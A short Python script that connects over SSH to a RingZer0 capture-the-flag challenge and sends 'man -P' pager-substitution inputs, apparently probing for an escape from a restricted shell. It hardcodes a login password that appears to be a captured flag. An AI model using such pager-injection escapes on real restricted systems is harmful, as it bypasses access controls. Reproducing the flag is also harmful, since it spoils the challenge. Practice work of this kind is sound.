#!/usr/bin/env python3
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.8
        time.sleep(0.05)
    return "".join(chunks)


def main():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=20)
    chan = client.invoke_shell(term="xterm", width=180, height=60)
    transcript = [read_some(chan, 3.0)]
    tests = [
        "man",
        "man whoami",
        "man -P nl whoami",
        "man -P uniq whoami",
        "man -P ul whoami",
        "man -P w whoami",
        "man -P who whoami",
    ]
    for payload in tests:
        chan.sendall(payload + "\n")
        transcript.append(f"\n$ {payload}\n")
        transcript.append(read_some(chan, 5.0))
        chan.sendall("q\n")
        transcript.append(read_some(chan, 1.0))
    chan.close()
    client.close()
    print("".join(transcript), end="")


if __name__ == "__main__":
    main()
